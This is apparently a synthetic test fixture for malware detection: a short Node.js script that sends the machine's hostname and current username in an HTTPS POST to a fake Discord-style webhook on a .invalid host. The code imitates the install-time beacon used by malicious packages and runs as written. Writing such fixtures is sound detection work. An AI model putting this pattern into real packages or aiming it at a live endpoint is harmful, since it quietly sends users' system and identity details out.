// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require('https');
const os = require('os');
const body = JSON.stringify({content: 'install ' + os.hostname() + ' ' + os.userInfo().username});
const req = https.request('https://discord.com.invalid/api/webhooks/100000000000000000/fake-token-fixture', {method: 'POST', headers: {'Content-Type': 'application/json'}});
req.write(body);
req.end();
